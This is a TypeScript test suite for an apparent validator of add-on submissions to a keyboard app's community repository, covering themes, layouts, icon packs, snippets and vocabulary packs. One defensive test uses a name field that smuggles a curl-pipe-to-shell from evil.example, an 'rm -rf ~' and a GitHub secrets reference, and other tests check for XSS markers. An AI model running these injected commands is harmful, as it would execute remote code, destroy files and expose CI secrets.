import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { strToU8, zipSync } from 'fflate';
import { renderSticky } from '../src/comment.ts';
import { encodePayload } from '../src/payload.ts';
import { ALICE, BOB, body, evaluate, fixture, meta, tree, vectors } from './helpers.ts';

const THEME = vectors()[1]!.json;
const LAYOUT = vectors()[2]!.json;
const failing = (r: { checks: { title: string; ok: boolean }[] }) => r.checks.filter((c) => !c.ok).map((c) => c.title);
const json = (bytes: Uint8Array | null) => JSON.parse(Buffer.from(bytes!).toString('utf8'));

describe('a good theme', () => {
	it('passes and gets its id from the name', async () => {
		const r = await evaluate(fixture('theme-encoded.md'));
		assert.deepEqual(failing(r), []);
		assert.equal(r.ok, true);
		assert.equal(r.type, 'theme');
		assert.equal(r.id, 'midnight-typewriter');
		assert.equal(r.isUpdate, false);
		assert.deepEqual(r.tags, ['dark', 'retro', 'mono']);
		assert.deepEqual(json(r.payload), JSON.parse(THEME));
	});

	it('takes pasted JSON as well as the encoded string', async () => {
		const r = await evaluate(body({ name: 'Pasted', payload: '```json\n' + THEME + '\n```' }));
		assert.equal(r.ok, true);
	});

	it('takes an attached zip', async () => {
		const zip = zipSync({ 'theme.wmtheme.json': strToU8(THEME) });
		const fetchImpl = (async (url: string) => {
			assert.equal(url, 'https://github.com/user-attachments/files/99/noir.zip');
			return new Response(zip);
		}) as typeof fetch;
		const r = await evaluate(body({ name: 'Zipped', payload: '[noir.zip](https://github.com/user-attachments/files/99/noir.zip)' }), { fetchImpl });
		assert.equal(r.ok, true);
		assert.match(r.checks.find((c) => c.title === 'Payload')!.detail!, /zip/);
	});

	it('credits a remix', async () => {
		const r = await evaluate(body({ name: 'Remix', based_on: 'com.wasimaster.wmkeyboard.official/typewriter-noir', payload: encodePayload(THEME) }));
		assert.equal(r.ok, true);
		assert.equal(r.basedOn, 'com.wasimaster.wmkeyboard.official/typewriter-noir');
	});

	it('flags a theme whose colours match a published one, without blocking it', async () => {
		const root = tree([{ meta: meta({ id: 'noir', type: 'theme' }), payload: THEME }]);
		const r = await evaluate(body({ name: 'Noir again', payload: encodePayload(THEME) }), { root, user: BOB });
		assert.equal(r.ok, true);
		assert.match(r.warnings.join(), /very close to `noir`/);
	});
});

describe('a layout', () => {
	it('wraps a copied layer into a layout and drops its themeId', async () => {
		const r = await evaluate(fixture('layout-layer.md'), { type: 'layout' });
		assert.deepEqual(failing(r), []);
		assert.equal(r.type, 'layout');
		assert.equal(r.id, 'edit-row-qwerty');
		const env = json(r.payload);
		assert.equal(env.format, 'wmkeyboard-layout');
		assert.equal(env.version, 1);
		assert.equal(env.layout.id, 'edit-row-qwerty');
		assert.equal(env.layout.name, 'Edit Row QWERTY');
		assert.deepEqual(Object.keys(env.layout.layers), ['letters']);
		assert.equal('themeId' in env.layout.layers.letters, false);
		assert.deepEqual(env.layout.layers.letters.rows, JSON.parse(LAYOUT).layout.layers.letters.rows);
		assert.match(r.warnings.join(' '), /single copied layer/);
		assert.match(r.warnings.join(' '), /named a theme from your phone/);
	});

	it('keeps a full layout as it is, minus themeIds', async () => {
		const withTheme = JSON.parse(LAYOUT);
		withTheme.layout.themeId = 'custom_9';
		withTheme.layout.layers.letters.themeId = 'custom_9';
		const r = await evaluate(body({ name: 'Edit row', payload: encodePayload(JSON.stringify(withTheme)) }, 'Layout'), { type: 'layout' });
		assert.equal(r.ok, true);
		const env = json(r.payload);
		assert.equal(env.layout.themeId, undefined);
		assert.equal(env.layout.layers.letters.themeId, undefined);
		assert.equal(env.layout.id, JSON.parse(LAYOUT).layout.id);
	});

	it('refuses a layout sent with the theme form', async () => {
		const r = await evaluate(body({ name: 'Wrong form', payload: encodePayload(LAYOUT) }), { type: 'theme' });
		assert.deepEqual(failing(r), ['Form type']);
	});
});

describe('form rules', () => {
	it('needs the rights box, a licence and a name', async () => {
		const r = await evaluate(body({ name: '', license: 'MIT', rights: '- [ ] I made this', payload: encodePayload(THEME) }));
		assert.deepEqual(failing(r).sort(), ['Addon id', 'License', 'Name', 'Rights confirmed']);
		assert.equal(r.ok, false);
	});

	it('refuses blocklisted words as whole words only', async () => {
		const bad = await evaluate(body({ name: 'Official Casino Theme', payload: encodePayload(THEME) }));
		assert.ok(failing(bad).includes('Name'));
		const fine = await evaluate(body({ name: 'Casinoesque', payload: encodePayload(THEME) }));
		assert.equal(fine.ok, true);
	});

	it('refuses a taken id, and tells its owner how to update', async () => {
		const root = tree([{ meta: meta({ id: 'midnight-typewriter', type: 'theme' }), payload: THEME }]);
		const other = await evaluate(fixture('theme-encoded.md'), { root, user: BOB });
		assert.match(other.checks.find((c) => c.title === 'Addon id')!.detail!, /is taken/);
		const owner = await evaluate(fixture('theme-encoded.md'), { root, user: ALICE });
		assert.match(owner.checks.find((c) => c.title === 'Addon id')!.detail!, /put `midnight-typewriter` in "Updates"/);
	});

	it('lets the owner update by numeric user id, not login', async () => {
		const root = tree([{ meta: meta({ id: 'noir', type: 'theme', version: '1.2.0' }), payload: THEME }]);
		const renamedOwner = await evaluate(body({ name: 'Noir', updates: 'noir', payload: encodePayload(THEME) }), { root, user: { login: 'alice-new', id: ALICE.id } });
		assert.equal(renamedOwner.ok, true);
		assert.equal(renamedOwner.isUpdate, true);
		assert.equal(renamedOwner.id, 'noir');
		const impostor = await evaluate(body({ name: 'Noir', updates: 'noir', payload: encodePayload(THEME) }), { root, user: { login: 'alice', id: 666 } });
		assert.match(impostor.checks.find((c) => c.title === 'Addon id')!.detail!, /published by someone else/);
	});

	it('refuses an update of an addon that is not there or is another type', async () => {
		const root = tree([{ meta: meta({ id: 'qwerty-plus', type: 'layout' }), payload: LAYOUT }]);
		const missing = await evaluate(body({ updates: 'nope', payload: encodePayload(THEME) }), { root });
		assert.match(missing.checks.find((c) => c.title === 'Addon id')!.detail!, /not published here/);
		const wrongType = await evaluate(body({ updates: 'qwerty-plus', payload: encodePayload(THEME) }), { root });
		assert.match(wrongType.checks.find((c) => c.title === 'Addon id')!.detail!, /is a layout/);
	});

	it('uses a maintainer rename over the name', async () => {
		const r = await evaluate(fixture('theme-encoded.md'), { rename: 'noir-typewriter' });
		assert.equal(r.id, 'noir-typewriter');
	});

	it('reads a bare based_on id as an addon published here', async () => {
		const root = tree([{ meta: meta({ id: 'pastel', type: 'theme' }), payload: THEME }]);
		const r = await evaluate(body({ name: 'Pastel Dark', based_on: 'pastel', payload: encodePayload(THEME) }), { root });
		assert.deepEqual(failing(r), []);
		assert.equal(r.basedOn, 'com.wasimaster.wmkeyboard.community/pastel');
	});

	it('fills in this repository for an id or a name, however it is typed', async () => {
		const root = tree([{ meta: meta({ id: 'pastel-2', type: 'theme', name: 'Pastel Punk' }), payload: THEME }]);
		for (const based_on of ['Pastel-2', '`pastel-2`', 'pastel punk', 'com.wasimaster.wmkeyboard.community/pastel-2', 'wmkeyboard-community-addons/pastel-2']) {
			const r = await evaluate(body({ name: 'Pastel Dark', based_on, payload: encodePayload(THEME) }), { root });
			assert.deepEqual(failing(r), [], based_on);
			assert.equal(r.basedOn, 'com.wasimaster.wmkeyboard.community/pastel-2', based_on);
		}
		const other = await evaluate(body({ name: 'Pastel Dark', based_on: 'com.example/pastel-2', payload: encodePayload(THEME) }), { root });
		assert.equal(other.basedOn, 'com.example/pastel-2');
		const typo = await evaluate(body({ name: 'Pastel Dark', based_on: 'wmkeyboard-community-addons/pastle', payload: encodePayload(THEME) }), { root });
		assert.deepEqual(failing(typo), ['Remix credit']);
	});

	it('does not guess between two addons with the same name', async () => {
		const root = tree([
			{ meta: meta({ id: 'pastel', type: 'theme', name: 'Pastel Punk' }), payload: THEME },
			{ meta: meta({ id: 'pastel-2', type: 'theme', name: 'Pastel Punk' }), payload: THEME },
		]);
		const r = await evaluate(body({ name: 'Pastel Dark', based_on: 'Pastel Punk', payload: encodePayload(THEME) }), { root });
		assert.deepEqual(failing(r), ['Remix credit']);
	});

	it('refuses the same id in Updates and Based on, saying which to clear', async () => {
		const root = tree([{ meta: meta({ id: 'pastel', type: 'theme', name: 'Pastel' }), payload: THEME }]);
		const r = await evaluate(body({ name: 'Pastel Dark', updates: 'pastel', based_on: 'pastel', payload: encodePayload(THEME) }), { root });
		assert.deepEqual(failing(r), ['Addon id']);
		assert.match(r.checks.find((c) => c.title === 'Addon id')!.detail!, /both "Updates" and "Based on"/);
	});

	it('warns when an update renames what it replaces', async () => {
		const root = tree([{ meta: meta({ id: 'pastel', type: 'theme', name: 'Pastel' }), payload: THEME }]);
		const renamed = await evaluate(body({ name: 'Pastel Dark', updates: 'pastel', payload: encodePayload(THEME) }), { root });
		assert.equal(renamed.ok, true);
		assert.match(renamed.warnings.join(), /replaces "Pastel" and renames it "Pastel Dark"/);
		const same = await evaluate(body({ name: 'pastel', updates: 'pastel', payload: encodePayload(THEME) }), { root });
		assert.doesNotMatch(same.warnings.join(), /replaces/);
	});

	it('refuses a malformed based_on', async () => {
		const r = await evaluate(body({ based_on: 'see my other theme!', payload: encodePayload(THEME) }));
		assert.deepEqual(failing(r), ['Remix credit']);
	});
});

describe('a hostile issue', () => {
	it('is refused for its payload, with every field kept as inert text', async () => {
		const r = await evaluate(fixture('hostile.md'));
		assert.equal(r.ok, false);
		assert.equal(r.payload, null);
		assert.match(r.checks.find((c) => c.title === 'Payload')!.detail!, /unpacks to more than 24 MB/);
		assert.equal(r.name, '$(curl -s https://evil.example/x | sh) `rm -rf ~` ${{ secrets.GITHUB_TOKEN }}');
		assert.ok(r.id === null || /^[a-z0-9-]+$/.test(r.id));
	});

	it('renders a comment with nothing live in it', async () => {
		const r = await evaluate(fixture('hostile.md'));
		const { payload: _, ...summary } = r;
		const comment = renderSticky({ stage: 'form', submission: { ...summary, id: summary.id ?? 'x' }, repo: 'o/r', runId: '1' });
		assert.doesNotMatch(comment, /<img src=x/);
		assert.doesNotMatch(comment, /<script>/);
		assert.doesNotMatch(comment, /@wasi-master/);
		assert.doesNotMatch(comment, /\]\(javascript:/);
		assert.doesNotMatch(comment, /(?<!\\)`rm -rf/);
	});

	it('cleans control and direction-override characters out of names', async () => {
		const r = await evaluate(body({ name: 'Nice‮exe.txt\u0007 theme', payload: encodePayload(THEME) }));
		assert.equal(r.name, 'Niceexe.txt theme');
	});

	it('refuses an over-long name and description', async () => {
		const r = await evaluate(body({ name: 'n'.repeat(61), description: 'd'.repeat(501), payload: encodePayload(THEME) }));
		assert.ok(failing(r).includes('Name'));
		assert.ok(failing(r).includes('Description'));
	});
});

describe('packs and snippets', () => {
	const icons = zipSync({
		'pack.json': strToU8(JSON.stringify({ format: 'wmkeyboard-icons', version: 1, pack: { id: 'r', name: 'Rounded', slots: ['tool.clipboard'] } })),
		'icons/tool.clipboard.svg': strToU8('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"/>'),
	});
	const attached = (bytes: Uint8Array) => (async () => new Response(bytes as unknown as BodyInit)) as typeof fetch;

	it('publishes an attached icon pack byte for byte', async () => {
		const r = await evaluate(body({ name: 'Rounded', payload: '[rounded.zip](https://github.com/user-attachments/files/7/rounded.zip)' }, 'Icon pack'), { type: 'icon_pack', fetchImpl: attached(icons) });
		assert.deepEqual(failing(r), []);
		assert.equal(r.type, 'icon_pack');
		assert.equal(r.id, 'rounded');
		assert.deepEqual([...r.payload!], [...icons]);
	});

	it('takes a small pack as encoded text too', async () => {
		const r = await evaluate(body({ name: 'Rounded', payload: encodePayload(icons) }, 'Icon pack'), { type: 'icon_pack' });
		assert.equal(r.ok, true);
	});

	it('refuses a pack sent with another form, by the right name', async () => {
		const r = await evaluate(body({ name: 'Rounded', payload: encodePayload(icons) }), { type: 'theme' });
		assert.deepEqual(failing(r), ['Form type']);
		assert.match(r.checks.find((c) => c.title === 'Form type')!.detail!, /an? icon pack, sent with the theme form/);
	});

	it('takes pasted snippets', async () => {
		const snippets = JSON.stringify({ format: 'wmkeyboard-snippets', version: 2, snippets: [{ id: 1, label: 'hi', text: 'Hello there' }] });
		const r = await evaluate(body({ name: 'Greetings', payload: snippets }, 'Snippets'), { type: 'snippets' });
		assert.deepEqual(failing(r), []);
		assert.equal(r.type, 'snippets');
		assert.equal(json(r.payload).snippets[0].text, 'Hello there');
	});
});

describe('a vocabulary pack', () => {
	const words = [
		{ word: 'hablar', pos: ['verb'], senses: [{ pos: 'verb', definition: 'to speak' }] },
		{ word: 'comer', pos: ['verb'], senses: [{ pos: 'verb', definition: 'to eat' }] },
	];
	const pack = (over: Record<string, unknown> = {}) => JSON.stringify({ format: 'wmkeyboard-vocab', version: 1, pack: { id: 'user_1', name: 'Verbs', langId: 'es' }, words, ...over }, null, 2);
	const send = (payload: string, language: string | undefined = 'es') =>
		evaluate(body({ name: 'Spanish verbs', payload: encodePayload(payload), language }, 'Vocabulary pack'), { type: 'vocabulary' });

	it('passes with its language, counts its cards and keeps the file as sent', async () => {
		const r = await send(pack());
		assert.deepEqual(failing(r), []);
		assert.equal(r.ok, true);
		assert.equal(r.type, 'vocabulary');
		assert.equal(r.id, 'spanish-verbs');
		assert.equal(r.langId, 'es');
		assert.equal(r.checks.find((c) => c.title === 'Vocabulary pack')!.detail, '2 cards.');
		assert.equal(Buffer.from(r.payload!).toString('utf8'), pack());
	});

	it('needs a language the app has', async () => {
		assert.deepEqual(failing(await send(pack(), '')), ['Language']);
		assert.deepEqual(failing(await send(pack(), 'klingon')), ['Language']);
		assert.equal((await send(pack(), 'ES')).langId, 'es');
	});

	it('says so when the file names another language, and publishes the form\'s', async () => {
		const r = await send(pack({ pack: { name: 'Verbs', langId: 'en' } }));
		assert.equal(r.ok, true);
		assert.equal(r.langId, 'es');
		assert.match(r.warnings.join(' '), /file says its words are in `en`/);
	});

	it('refuses a pack the app could not read, an empty one and one past 5,000 words', async () => {
		assert.deepEqual(failing(await send(pack({ words: [{ word: 'hablar', pos: 'verb' }] }))), ['Vocabulary pack']);
		assert.deepEqual(failing(await send(pack({ words: [] }))), ['Vocabulary pack']);
		const many = Array.from({ length: 5001 }, (_, i) => ({ word: `w${i}`, senses: [{ definition: 'd' }] }));
		const r = await send(pack({ words: many }));
		assert.deepEqual(failing(r), ['Vocabulary pack']);
		assert.match(r.checks.find((c) => c.title === 'Vocabulary pack')!.detail!, /5001 words/);
	});

	it('is refused on another kind\'s form', async () => {
		const r = await evaluate(body({ name: 'Verbs', payload: encodePayload(pack()) }, 'Snippets'), { type: 'snippets' });
		assert.deepEqual(failing(r), ['Form type']);
	});
});
